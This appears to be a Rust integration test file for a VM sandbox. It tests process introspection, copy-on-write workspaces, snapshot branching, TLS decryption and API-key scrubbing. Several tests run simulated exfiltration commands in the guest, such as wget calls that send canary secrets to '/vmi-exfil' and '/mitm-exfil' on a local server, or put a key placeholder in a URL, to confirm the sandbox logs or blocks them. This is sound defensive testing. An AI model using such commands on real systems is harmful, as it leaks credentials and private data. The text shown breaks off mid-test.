
#[test]
fn vmi_level3_process_monitoring_and_frozen_inspection() {
    let dir = TempDir::new().expect("tempdir");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join(".env"), "API_KEY=vmi_canary_123\n").unwrap();

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_cb = events.clone();

    let mut cfg = test_vm_config();
    cfg.mounts.push(MountSpec {
        host_path: workspace,
        guest_path: "/workspace".into(),
        read_only: true,
        copy_on_write: false,
    });
    cfg.monitor = MonitorConfig {
        audit_callback: Some(Arc::new(move |ev| {
            events_cb.lock().unwrap().push(ev);
        })),
        audit_file: None,
        audit_enabled: true,
        ask_net: false,
        ask_fs_write: false,
        ask_sensitive_read: false,
        freeze_on_ask: false,
        approval_callback: None,
    };

    let vm = Arc::new(Vm::boot(cfg).expect("boot VM with VMI"));
    let offsets = vm
        .vmi_offsets()
        .expect("VMI should auto-calibrate Linux task_struct offsets from SharedMemory at boot");
    assert!(offsets.comm_off > 0);
    assert!(offsets.pid_off > 0);
    assert_eq!(offsets.tgid_off, offsets.pid_off + 4);

    // 1. Trigger a 9P sensitive read with `cat` and verify process attribution + proc.exec
    let r = vm
        .exec(&ExecOptions::shell("cat /workspace/.env"))
        .expect("cat .env");
    assert_eq!(r.exit_code, Some(0));
    assert!(r.stdout_lossy().contains("vmi_canary_123"));

    // 2. Start a longer-lived guest process, freeze the ENTIRE VM, and inspect processes WHILE FROZEN
    let vm_bg = vm.clone();
    let bg = std::thread::spawn(move || {
        vm_bg
            .exec(&ExecOptions::shell("sleep 0.6"))
            .expect("sleep exec")
    });
    std::thread::sleep(Duration::from_millis(120));
    assert!(vm.pause(), "pause VM");
    assert!(vm.is_paused());

    let frozen_procs = vm.active_processes();
    assert!(
        frozen_procs.iter().any(|p| p.comm == "kthreadd"),
        "expected kthreadd in frozen VMI table: {frozen_procs:?}"
    );
    assert!(
        frozen_procs.iter().any(|p| p.comm == "sleep"),
        "expected running `sleep` process in frozen VMI table without unfreezing: {frozen_procs:?}"
    );

    vm.resume();
    let bg_res = bg.join().expect("join sleep");
    assert_eq!(bg_res.exit_code, Some(0));
    vm.shutdown();

    let evs = events.lock().unwrap();
    assert!(
        evs.iter().any(
            |e| matches!(e, AuditEvent::ProcExec { comm, pid, .. } if comm == "cat" && *pid > 0)
        ),
        "expected proc.exec for cat in VMI audit events"
    );
    assert!(
        evs.iter().any(|e| matches!(
            e,
            AuditEvent::FsOp { path, proc: Some(p), .. }
            if path == "/workspace/.env" && p.comm == "cat" && p.pid > 0
        )),
        "expected FsOp for /workspace/.env attributed to guest process `cat`: {:?}",
        evs.iter()
            .filter(|e| matches!(e, AuditEvent::FsOp { .. }))
            .collect::<Vec<_>>()
    );
}

#[test]
fn cow_workspace_diff_discard_and_commit() {
    let dir = TempDir::new().expect("tempdir");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("keep.txt"), "original-keep\n").unwrap();
    std::fs::write(workspace.join("edit.txt"), "v1\n").unwrap();
    std::fs::write(workspace.join("remove.txt"), "delete-me\n").unwrap();

    let mut cfg = test_vm_config();
    cfg.mounts.push(MountSpec {
        host_path: workspace.clone(),
        guest_path: "/workspace".into(),
        read_only: false,
        copy_on_write: true,
    });

    let vm = Vm::boot(cfg).expect("boot VM with :cow mount");

    // 1. Mutate files heavily inside guest (:cow overlay only)
    let r1 = vm
        .exec(&ExecOptions::shell(
            "printf 'v2-cow\\n' > /workspace/edit.txt && \
             printf 'brand-new\\n' > /workspace/new.txt && \
             rm /workspace/remove.txt && \
             mv /workspace/keep.txt /workspace/renamed.txt && \
             mkdir -p /workspace/sub && printf 'nested\\n' > /workspace/sub/deep.txt && \
             cat /workspace/edit.txt /workspace/new.txt /workspace/renamed.txt /workspace/sub/deep.txt",
        ))
        .expect("cow mutations");
    assert_eq!(r1.exit_code, Some(0), "stderr: {}", r1.stderr_lossy());
    assert_eq!(
        r1.stdout_lossy(),
        "v2-cow\nbrand-new\noriginal-keep\nnested\n"
    );

    // 2. Host directory must be 100% UNTOUCHED!
    assert_eq!(
        std::fs::read_to_string(workspace.join("keep.txt")).unwrap(),
        "original-keep\n"
    );
    assert_eq!(
        std::fs::read_to_string(workspace.join("edit.txt")).unwrap(),
        "v1\n"
    );
    assert!(workspace.join("remove.txt").exists());
    assert!(!workspace.join("new.txt").exists());
    assert!(!workspace.join("renamed.txt").exists());
    assert!(!workspace.join("sub").exists());

    // 3. Diff & staged file inspection from host
    let diff = vm.workspace_diff("/workspace").expect("cow diff");
    assert!(
        diff.created.iter().any(|path| path == "new.txt"),
        "{diff:?}"
    );
    assert!(
        diff.created.iter().any(|path| path == "renamed.txt"),
        "{diff:?}"
    );
    assert!(
        diff.created.iter().any(|path| path == "sub/deep.txt"),
        "{diff:?}"
    );
    assert_eq!(diff.modified, vec!["edit.txt".to_string()]);
    assert!(
        diff.deleted.iter().any(|path| path == "remove.txt"),
        "{diff:?}"
    );
    assert!(
        diff.deleted.iter().any(|path| path == "keep.txt"),
        "{diff:?}"
    );
    assert_eq!(
        vm.read_workspace_file("/workspace", "edit.txt")
            .unwrap()
            .as_deref(),
        Some(b"v2-cow\n".as_slice())
    );

    // 4. Discard resets guest view cleanly back to unmodified host state
    vm.discard_workspace("/workspace").expect("discard cow");
    assert!(vm.workspace_diff("/workspace").unwrap().is_empty());
    let r_reset = vm
        .exec(&ExecOptions::shell(
            "cat /workspace/edit.txt /workspace/keep.txt /workspace/remove.txt && test ! -e /workspace/new.txt && echo DISCARD_OK",
        ))
        .expect("verify discard");
    assert_eq!(
        r_reset.exit_code,
        Some(0),
        "stderr: {}",
        r_reset.stderr_lossy()
    );
    assert_eq!(
        r_reset.stdout_lossy(),
        "v1\noriginal-keep\ndelete-me\nDISCARD_OK\n"
    );

    // 5. Re-mutate and COMMIT to host directory
    let r2 = vm
        .exec(&ExecOptions::shell(
            "printf 'committed-v3\\n' > /workspace/edit.txt && printf 'final\\n' > /workspace/committed.txt && rm /workspace/remove.txt",
        ))
        .expect("re-mutate before commit");
    assert_eq!(r2.exit_code, Some(0), "stderr: {}", r2.stderr_lossy());

    let applied = vm.commit_workspace("/workspace").expect("commit cow");
    assert_eq!(applied.created, vec!["committed.txt".to_string()]);
    assert_eq!(applied.modified, vec!["edit.txt".to_string()]);
    assert_eq!(applied.deleted, vec!["remove.txt".to_string()]);
    assert!(vm.workspace_diff("/workspace").unwrap().is_empty());

    assert_eq!(
        std::fs::read_to_string(workspace.join("edit.txt")).unwrap(),
        "committed-v3\n"
    );
    assert_eq!(
        std::fs::read_to_string(workspace.join("committed.txt")).unwrap(),
        "final\n"
    );
    assert!(!workspace.join("remove.txt").exists());
    assert!(workspace.join("keep.txt").exists());

    vm.shutdown();
}

#[test]
fn os_snapshot_and_counterfactual_branching() {
    let dir = TempDir::new().expect("tempdir");
    let disk_path = dir.path().join("base.ext4");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("host_orig.txt"), "host-seed\n").unwrap();
    std::fs::write(workspace.join(".env"), "SECRET=counterfactual_42\n").unwrap();

    // 1. Seed a clean base disk once so we can verify its SHA-256 never changes during snapshot + branching
    {
        let mut init_cfg = test_vm_config();
        init_cfg.data_disk = Some(disk_path.clone());
        let init_vm = Vm::boot(init_cfg).expect("seed base disk");
        init_vm.shutdown();
    }
    let disk_sha_before = unkernel_rs::cache::sha256_file(&disk_path).expect("hash base disk");

    // 2. Boot parent VM in full COW mode (ext4 --disk-snapshot + 9P :cow), write shared checkpoint state
    let mut cfg = test_vm_config();
    cfg.data_disk = Some(disk_path.clone());
    cfg.data_disk_snapshot = true;
    cfg.mounts.push(MountSpec {
        host_path: workspace.clone(),
        guest_path: "/workspace".into(),
        read_only: false,
        copy_on_write: true,
    });

    let parent = Vm::boot(cfg).expect("boot parent VM");
    let mut prep = ExecOptions::shell(
        "echo checkpoint-etc > /etc/base_marker && echo checkpoint-ws > /workspace/base.txt",
    );
    prep.user = Some("root".into());
    let prep_res = parent.exec(&prep).expect("write checkpoint state");
    assert_eq!(
        prep_res.exit_code,
        Some(0),
        "stderr: {}",
        prep_res.stderr_lossy()
    );

    // 3. Capture forkable Tier-A VmSnapshot (flushes guest ext4 page cache + clones COW blocks & 9P overlay)
    let snap = parent.snapshot().expect("capture VmSnapshot");
    assert!(
        snap.disk
            .as_ref()
            .expect("disk snapshot")
            .dirty_block_count()
            > 0,
        "expected dirty ext4 blocks in DiskSnapshot"
    );
    assert_eq!(snap.workspaces.len(), 1);
    parent.shutdown();

    // 4. Fork Branch A (ALLOWS sensitive .env reads) and Branch B (DENIES sensitive .env reads)
    let mon_allow = MonitorConfig {
        ask_sensitive_read: true,
        approval_callback: Some(Arc::new(|_| ApprovalDecision::AllowOnce)),
        ..MonitorConfig::default()
    };
    let mon_deny = MonitorConfig {
        ask_sensitive_read: true,
        approval_callback: Some(Arc::new(|_| ApprovalDecision::DenyOnce)),
        ..MonitorConfig::default()
    };

    let branch_a = snap
        .boot_branch(None, Some(mon_allow))
        .expect("boot Branch A");
    let branch_b = snap
        .boot_branch(None, Some(mon_deny))
        .expect("boot Branch B");

    // 5. Verify both branches inherit the exact checkpoint state, receive opposite security policies,
    //    and diverge completely independently on BOTH ext4 OS disk AND :cow workspace!
    let mut cmd_a = ExecOptions::shell(
        "cat /etc/base_marker && cat /workspace/base.txt && cat /workspace/.env && \
         echo only-a > /etc/branch_a && echo ws-a > /workspace/a.txt",
    );
    cmd_a.user = Some("root".into());
    let ra = branch_a.exec(&cmd_a).expect("exec Branch A");
    assert_eq!(ra.exit_code, Some(0), "stderr: {}", ra.stderr_lossy());
    assert!(ra.stdout_lossy().contains("checkpoint-etc"));
    assert!(ra.stdout_lossy().contains("checkpoint-ws"));
    assert!(ra.stdout_lossy().contains("SECRET=counterfactual_42"));

    let mut cmd_b = ExecOptions::shell(
        "cat /etc/base_marker && cat /workspace/base.txt && \
         (cat /workspace/.env 2>&1; echo ENV_RC=$?) && \
         test ! -e /etc/branch_a && test ! -e /workspace/a.txt && \
         echo only-b > /etc/branch_b && echo ws-b > /workspace/b.txt && echo BRANCH_B_ISOLATED",
    );
    cmd_b.user = Some("root".into());
    let rb = branch_b.exec(&cmd_b).expect("exec Branch B");
    assert_eq!(rb.exit_code, Some(0), "stderr: {}", rb.stderr_lossy());
    assert!(rb.stdout_lossy().contains("checkpoint-etc"));
    assert!(rb.stdout_lossy().contains("checkpoint-ws"));
    assert!(!rb.stdout_lossy().contains("SECRET=counterfactual_42"));
    assert!(!rb.stdout_lossy().contains("ENV_RC=0"));
    assert!(rb.stdout_lossy().contains("BRANCH_B_ISOLATED"));

    // Confirm Branch A still never saw Branch B's writes
    let verify_a = branch_a
        .exec(&ExecOptions::shell(
            "test ! -e /etc/branch_b && test ! -e /workspace/b.txt && cat /etc/branch_a && cat /workspace/a.txt",
        ))
        .expect("verify Branch A isolation");
    assert_eq!(verify_a.exit_code, Some(0));
    assert_eq!(verify_a.stdout_lossy(), "only-a\nws-a\n");

    let diff_a = branch_a.workspace_diff("/workspace").unwrap();
    let diff_b = branch_b.workspace_diff("/workspace").unwrap();
    assert!(diff_a.created.iter().any(|path| path == "a.txt"));
    assert!(!diff_a.created.iter().any(|path| path == "b.txt"));
    assert!(diff_b.created.iter().any(|path| path == "b.txt"));
    assert!(!diff_b.created.iter().any(|path| path == "a.txt"));

    branch_a.shutdown();
    branch_b.shutdown();

    // 6. Real host disk image and host workspace directory are 100% untouched!
    let disk_sha_after = unkernel_rs::cache::sha256_file(&disk_path).expect("hash base disk after");
    assert_eq!(
        disk_sha_before, disk_sha_after,
        "base ext4 disk must remain byte-for-byte untouched across snapshot + branching"
    );
    assert!(!workspace.join("base.txt").exists());
    assert!(!workspace.join("a.txt").exists());
    assert!(!workspace.join("b.txt").exists());
    assert_eq!(
        std::fs::read_to_string(workspace.join("host_orig.txt")).unwrap(),
        "host-seed\n"
    );
}

#[test]
fn cli_serve_vmi_cow_and_snapshot_restore() {
    let bin = env!("CARGO_BIN_EXE_unkernel-rs");
    let dir = TempDir::new().expect("tempdir");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("seed.txt"), "seed-v1\n").unwrap();

    let mut child = Command::new(bin)
        .args([
            "serve",
            "--offline",
            "--mount",
            &format!("{}:/workspace:cow", workspace.display()),
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn unkernel-rs serve");

    let mut stdin = child.stdin.take().unwrap();
    let stdout = child.stdout.take().unwrap();
    let mut reader = BufReader::new(stdout);

    let read_id =
        |reader: &mut BufReader<std::process::ChildStdout>, want_id: &str| -> serde_json::Value {
            let mut line = String::new();
            loop {
                line.clear();
                let n = reader.read_line(&mut line).expect("read line");
                assert!(n > 0, "serve stdout closed waiting for id={want_id}");
                let v: serde_json::Value = serde_json::from_str(&line).expect("parse JSON");
                if v["id"].as_str() == Some(want_id) {
                    return v;
                }
            }
        };

    // 1. Ready handshake includes vmi_calibrated: true
    let mut line = String::new();
    reader.read_line(&mut line).expect("read ready");
    let ready: serde_json::Value = serde_json::from_str(&line).expect("parse ready");
    assert_eq!(ready["ready"], true);
    assert_eq!(ready["vmi_calibrated"], true);

    // 2. Query live processes via VMI
    writeln!(stdin, "{{\"id\":\"procs1\",\"procs\":true}}").unwrap();
    stdin.flush().unwrap();
    let p = read_id(&mut reader, "procs1");
    assert_eq!(p["ok"], true);
    assert!(
        p["procs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| x["comm"] == "kthreadd")
    );

    // 3. Write checkpoint file into :cow workspace, verify diff, take snapshot "cp1"
    writeln!(
        stdin,
        "{{\"id\":\"w1\",\"cmd\":\"printf 'cp1-val\\\\n' > /workspace/cp1.txt\"}}"
    )
    .unwrap();
    stdin.flush().unwrap();
    let w1 = read_id(&mut reader, "w1");
    assert_eq!(w1["exit_code"], 0);

    writeln!(stdin, "{{\"id\":\"d1\",\"diff\":\"/workspace\"}}").unwrap();
    stdin.flush().unwrap();
    let d1 = read_id(&mut reader, "d1");
    assert_eq!(d1["ok"], true);
    assert_eq!(d1["diff"]["created"], serde_json::json!(["cp1.txt"]));

    writeln!(stdin, "{{\"id\":\"s1\",\"snapshot\":\"cp1\"}}").unwrap();
    stdin.flush().unwrap();
    let s1 = read_id(&mut reader, "s1");
    assert_eq!(s1["ok"], true);
    assert_eq!(s1["cow_workspaces"], 1);

    // 4. Write ephemeral mutation AFTER snapshot, then restore "cp1"
    writeln!(
        stdin,
        "{{\"id\":\"w2\",\"cmd\":\"printf 'post-snap\\\\n' > /workspace/later.txt\"}}"
    )
    .unwrap();
    stdin.flush().unwrap();
    let w2 = read_id(&mut reader, "w2");
    assert_eq!(w2["exit_code"], 0);

    writeln!(stdin, "{{\"id\":\"r1\",\"restore\":\"cp1\"}}").unwrap();
    stdin.flush().unwrap();
    let r1 = read_id(&mut reader, "r1");
    assert_eq!(r1["ok"], true, "restore failed: {r1}");
    assert_eq!(r1["restored"], "cp1");
    assert_eq!(r1["vmi_calibrated"], true);

    // 5. Restored VM has cp1.txt AND seed.txt, but NOT later.txt, and host dir is still untouched!
    writeln!(
        stdin,
        "{{\"id\":\"chk\",\"cmd\":\"cat /workspace/seed.txt /workspace/cp1.txt && test ! -e /workspace/later.txt && echo RESTORED_OK\"}}"
    )
    .unwrap();
    stdin.flush().unwrap();
    let chk = read_id(&mut reader, "chk");
    assert_eq!(chk["exit_code"], 0, "chk failed: {chk}");
    assert_eq!(chk["stdout"], "seed-v1\ncp1-val\nRESTORED_OK\n");
    assert!(!workspace.join("cp1.txt").exists());
    assert!(!workspace.join("later.txt").exists());

    // 6. Clean shutdown
    writeln!(stdin, "{{\"shutdown\":true}}").unwrap();
    stdin.flush().unwrap();
    let status = child.wait().expect("wait child");
    assert!(status.success());
}

fn spawn_local_https_server(
    response_body: &'static str,
) -> (u16, Arc<AtomicBool>, std::thread::JoinHandle<()>) {
    use rcgen::{CertificateParams, KeyPair, SanType};
    use rustls::pki_types::{CertificateDer, PrivateKeyDer};
    use rustls::{ServerConfig, ServerConnection, StreamOwned};

    let key = KeyPair::generate_for(&rcgen::PKCS_ECDSA_P256_SHA256).expect("gen server key");
    let mut params = CertificateParams::default();
    params
        .subject_alt_names
        .push(SanType::IpAddress("10.0.2.2".parse().unwrap()));
    params
        .subject_alt_names
        .push(SanType::IpAddress("127.0.0.1".parse().unwrap()));
    let cert = params.self_signed(&key).expect("self-sign server cert");

    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let mut srv_cfg = ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![CertificateDer::from(cert.der().to_vec())],
            PrivateKeyDer::try_from(key.serialize_der()).unwrap(),
        )
        .expect("rustls ServerConfig");
    srv_cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    let srv_cfg = Arc::new(srv_cfg);

    let listener = TcpListener::bind("127.0.0.1:0").expect("bind local HTTPS server");
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();

    let stop = Arc::new(AtomicBool::new(false));
    let stop_t = stop.clone();

    let handle = std::thread::spawn(move || {
        while !stop_t.load(Ordering::Relaxed) {
            match listener.accept() {
                Ok((tcp, _)) => {
                    let _ = tcp.set_nonblocking(false);
                    let _ = tcp.set_read_timeout(Some(Duration::from_secs(5)));
                    let _ = tcp.set_write_timeout(Some(Duration::from_secs(5)));
                    if let Ok(conn) = ServerConnection::new(srv_cfg.clone()) {
                        let mut tls = StreamOwned::new(conn, tcp);
                        let mut req = [0u8; 2048];
                        let _ = tls.read(&mut req);
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                            response_body.len(),
                            response_body
                        );
                        let _ = tls.write_all(resp.as_bytes());
                        let _ = tls.flush();
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => break,
            }
        }
    });

    (port, stop, handle)
}

#[test]
fn vmi_tls_decrypts_guest_https_from_shared_memory_and_writes_keylog() {
    let (port, stop_srv, srv_handle) = spawn_local_https_server("HTTPS_VMI_RESPONSE_42");
    let dir = TempDir::new().expect("tempdir");
    let keylog_path = dir.path().join("sslkeylog.txt");

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_cb = events.clone();

    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        allow_lan: true,
        vmi_tls: true,
        tls_keylog_file: Some(open_audit_file(&keylog_path).expect("open keylog")),
        ..NetConfig::default()
    };
    cfg.monitor = MonitorConfig {
        audit_callback: Some(Arc::new(move |ev| {
            events_cb.lock().unwrap().push(ev);
        })),
        audit_enabled: true,
        ..MonitorConfig::default()
    };

    let vm = Vm::boot(cfg).expect("boot VM with --vmi-tls");
    // Wait briefly for DHCP lease
    let _ = vm.exec(&ExecOptions::shell(
        "for i in 1 2 3 4 5 6 7 8 9 10; do ip addr show eth0 | grep -q 10.0.2.15 && break; sleep 0.1; done",
    ));

    // Guest makes a real OpenSSL 3.x TLS 1.3 HTTPS request (zero CA injection!)
    let r = vm
        .exec(&ExecOptions::shell(format!(
            "wget --no-check-certificate -q -T 5 -O - 'https://10.0.2.2:{port}/vmi-exfil?secret=canary_999'"
        )))
        .expect("guest https wget");
    assert_eq!(r.exit_code, Some(0), "stderr: {}", r.stderr_lossy());
    assert_eq!(r.stdout_lossy(), "HTTPS_VMI_RESPONSE_42");

    vm.shutdown();
    stop_srv.store(true, Ordering::Relaxed);
    let _ = srv_handle.join();

    let evs = events.lock().unwrap();
    let tls_events: Vec<&AuditEvent> = evs
        .iter()
        .filter(|e| matches!(e, AuditEvent::NetTlsDecrypted { .. }))
        .collect();

    assert!(
        tls_events.iter().any(|e| matches!(
            e,
            AuditEvent::NetTlsDecrypted { method, direction, preview, .. }
            if method == "vmi" && direction == "tx" && preview.contains("/vmi-exfil?secret=canary_999")
        )),
        "expected VMI-decrypted HTTPS TX request in audit events: {tls_events:?}"
    );
    assert!(
        tls_events.iter().any(|e| matches!(
            e,
            AuditEvent::NetTlsDecrypted { method, direction, preview, .. }
            if method == "vmi" && direction == "rx" && preview.contains("HTTPS_VMI_RESPONSE_42")
        )),
        "expected VMI-decrypted HTTPS RX response in audit events: {tls_events:?}"
    );
    assert!(
        evs.iter().any(|e| matches!(
            e,
            AuditEvent::NetHttp { method, path, .. }
            if method == "GET" && path == "/vmi-exfil?secret=canary_999"
        )),
        "expected NetHttp parsed from VMI-decrypted HTTPS TX"
    );

    let keylog = std::fs::read_to_string(&keylog_path).expect("read keylog");
    assert!(
        keylog.contains("CLIENT_TRAFFIC_SECRET_0 ") || keylog.contains("CLIENT_RANDOM "),
        "expected Wireshark SSLKEYLOGFILE client secret entry, got: {keylog:?}"
    );
}

#[test]
fn mitm_tls_proxy_decrypts_guest_https_with_ephemeral_ca() {
    let (port, stop_srv, srv_handle) = spawn_local_https_server("HTTPS_MITM_RESPONSE_77");

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_cb = events.clone();

    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        allow_lan: true,
        mitm_tls: true,
        mitm_insecure_upstream: true,
        ..NetConfig::default()
    };
    cfg.monitor = MonitorConfig {
        audit_callback: Some(Arc::new(move |ev| {
            events_cb.lock().unwrap().push(ev);
        })),
        audit_enabled: true,
        ..MonitorConfig::default()
    };

    let vm = Vm::boot(cfg).expect("boot VM with --mitm-tls");
    assert!(
        vm.mitm_ca_pem()
            .is_some_and(|p| p.contains("BEGIN CERTIFICATE")),
        "expected ephemeral MITM Root CA PEM"
    );

    let _ = vm.exec(&ExecOptions::shell(
        "for i in 1 2 3 4 5 6 7 8 9 10; do ip addr show eth0 | grep -q 10.0.2.15 && break; sleep 0.1; done",
    ));

    // NOTE: NO --no-check-certificate! Alpine's OpenSSL ssl_client validates our ephemeral MITM CA
    // + dynamically signed IP:10.0.2.2 leaf certificate!
    let r = vm
        .exec(&ExecOptions::shell(format!(
            "wget -q -T 5 -O - 'https://10.0.2.2:{port}/mitm-exfil?secret=mitm_777'"
        )))
        .expect("guest https wget via MITM");
    assert_eq!(r.exit_code, Some(0), "stderr: {}", r.stderr_lossy());
    assert_eq!(r.stdout_lossy(), "HTTPS_MITM_RESPONSE_77");

    vm.shutdown();
    stop_srv.store(true, Ordering::Relaxed);
    let _ = srv_handle.join();

    let evs = events.lock().unwrap();
    let tls_events: Vec<&AuditEvent> = evs
        .iter()
        .filter(|e| matches!(e, AuditEvent::NetTlsDecrypted { .. }))
        .collect();

    assert!(
        tls_events.iter().any(|e| matches!(
            e,
            AuditEvent::NetTlsDecrypted { method, direction, preview, .. }
            if method == "mitm" && direction == "tx" && preview.contains("/mitm-exfil?secret=mitm_777")
        )),
        "expected MITM-decrypted HTTPS TX request in audit events: {tls_events:?}"
    );
    assert!(
        tls_events.iter().any(|e| matches!(
            e,
            AuditEvent::NetTlsDecrypted { method, direction, preview, .. }
            if method == "mitm" && direction == "rx" && preview.contains("HTTPS_MITM_RESPONSE_77")
        )),
        "expected MITM-decrypted HTTPS RX response in audit events: {tls_events:?}"
    );
    assert!(
        evs.iter().any(|e| matches!(
            e,
            AuditEvent::NetHttp { method, path, .. }
            if method == "GET" && path == "/mitm-exfil?secret=mitm_777"
        )),
        "expected NetHttp parsed from MITM-decrypted HTTPS TX"
    );
}

#[test]
fn mitm_tls_secret_injection_proxies_and_scrubs_without_guest_exposure() {
    use rcgen::{CertificateParams, KeyPair, SanType};
    use rustls::pki_types::{CertificateDer, PrivateKeyDer};
    use rustls::{ServerConfig, ServerConnection, StreamOwned};
    use unkernel_rs::SecretBinding;

    const REAL_SECRET: &str = "sk-real-supersecret-99999";

    // Local HTTPS server that captures the Authorization header and intentionally echoes it back.
    let key = KeyPair::generate_for(&rcgen::PKCS_ECDSA_P256_SHA256).expect("gen server key");
    let mut params = CertificateParams::default();
    params
        .subject_alt_names
        .push(SanType::IpAddress("10.0.2.2".parse().unwrap()));
    params
        .subject_alt_names
        .push(SanType::IpAddress("127.0.0.1".parse().unwrap()));
    let cert = params.self_signed(&key).expect("self-sign server cert");
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let mut srv_cfg = ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![CertificateDer::from(cert.der().to_vec())],
            PrivateKeyDer::try_from(key.serialize_der()).unwrap(),
        )
        .expect("rustls ServerConfig");
    srv_cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    let srv_cfg = Arc::new(srv_cfg);

    let listener = TcpListener::bind("127.0.0.1:0").expect("bind secret echo HTTPS server");
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();

    let stop = Arc::new(AtomicBool::new(false));
    let stop_t = stop.clone();
    let seen_auth: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let seen_auth_t = seen_auth.clone();
    let srv_handle = std::thread::spawn(move || {
        while !stop_t.load(Ordering::Relaxed) {
            match listener.accept() {
                Ok((tcp, _)) => {
                    let _ = tcp.set_nonblocking(false);
                    let _ = tcp.set_read_timeout(Some(Duration::from_secs(3)));
                    let tls = ServerConnection::new(srv_cfg.clone()).unwrap();
                    let mut stream = StreamOwned::new(tls, tcp);
                    let mut req_buf = [0u8; 4096];
                    let n = match stream.read(&mut req_buf) {
                        Ok(n) if n > 0 => n,
                        _ => continue,
                    };
                    let req = String::from_utf8_lossy(&req_buf[..n]);
                    let auth = req
                        .lines()
                        .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                        .unwrap_or("")
                        .to_string();
                    seen_auth_t.lock().unwrap().push(auth.clone());
                    let body = format!("ECHO[{auth}]");
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                }
                Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => break,
            }
        }
    });

    let binding = SecretBinding::new("TEST_API_KEY", REAL_SECRET, vec!["10.0.2.2".into()])
        .expect("create SecretBinding");
    let placeholder = binding.placeholder.clone();

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_cb = events.clone();

    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        allow_lan: true,
        mitm_tls: true,
        mitm_insecure_upstream: true,
        secrets: vec![binding],
        ..NetConfig::default()
    };
    cfg.monitor = MonitorConfig {
        audit_callback: Some(Arc::new(move |ev| {
            events_cb.lock().unwrap().push(ev);
        })),
        audit_enabled: true,
        ..MonitorConfig::default()
    };

    let vm = Vm::boot(cfg).expect("boot VM with secret injection");
    let _ = vm.exec(&ExecOptions::shell(
        "for i in 1 2 3 4 5 6 7 8 9 10; do ip addr show eth0 | grep -q 10.0.2.15 && break; sleep 0.1; done",
    ));

    // 1. Guest env contains ONLY the placeholder, never the real secret.
    let env_out = vm
        .exec(&ExecOptions::shell("printf '%s' \"$TEST_API_KEY\""))
        .expect("read guest env")
        .stdout_lossy();
    assert_eq!(env_out, placeholder);
    assert!(!env_out.contains(REAL_SECRET));

    // 2. Authorized HTTPS header injection works, AND reflected secret in response is scrubbed.
    let r = vm
        .exec(&ExecOptions::shell(format!(
            "wget -q -T 5 --header=\"Authorization: Bearer $TEST_API_KEY\" -O - 'https://10.0.2.2:{port}/secret-test'"
        )))
        .expect("guest https wget with secret header");
    assert_eq!(r.exit_code, Some(0), "stderr: {}", r.stderr_lossy());
    let guest_body = r.stdout_lossy();
    assert!(
        guest_body.contains("UK_REDACTED_"),
        "expected reflected secret scrubbed with UK_REDACTED_ mask, got: {guest_body:?}"
    );
    assert!(
        guest_body.ends_with(']'),
        "expected intact Content-Length framing (ending with ']'), got: {guest_body:?}"
    );
    assert!(
        !guest_body.contains(REAL_SECRET),
        "REAL SECRET LEAKED BACK TO GUEST: {guest_body:?}"
    );
    assert!(
        seen_auth
            .lock()
            .unwrap()
            .iter()
            .any(|h| h.contains(REAL_SECRET)),
        "expected upstream server to receive real Authorization header, got: {:?}",
        *seen_auth.lock().unwrap()
    );

    // 3. Attempting to leak placeholder in URL query string must be blocked.
    let leak_url = vm
        .exec(&ExecOptions::shell(format!(
            "wget -q -T 3 -O - \"https://10.0.2.2:{port}/leak?k=$TEST_API_KEY\""
        )))
        .expect("guest url leak attempt");
    assert_ne!(leak_url.exit_code, Some(0), "URL leak must be blocked");

    // 4. Plaintext HTTP carrying the placeholder must be blocked.
    let plain_listener = TcpListener::bind("127.0.0.1:0").expect("bind plain listener");
    let plain_port = plain_listener.local_addr().unwrap().port();
    let leak_plain = vm
        .exec(&ExecOptions::shell(format!(
            "wget -q -T 3 --header=\"Authorization: Bearer $TEST_API_KEY\" -O - 'http://10.0.2.2:{plain_port}/plain'"
        )))
        .expect("guest plaintext leak attempt");
    assert_ne!(
        leak_plain.exit_code,
        Some(0),
        "plaintext leak must be blocked"
    );
    drop(plain_listener);

    vm.shutdown();
    stop.store(true, Ordering::Relaxed);
    let _ = srv_handle.join();

    let evs = events.lock().unwrap();
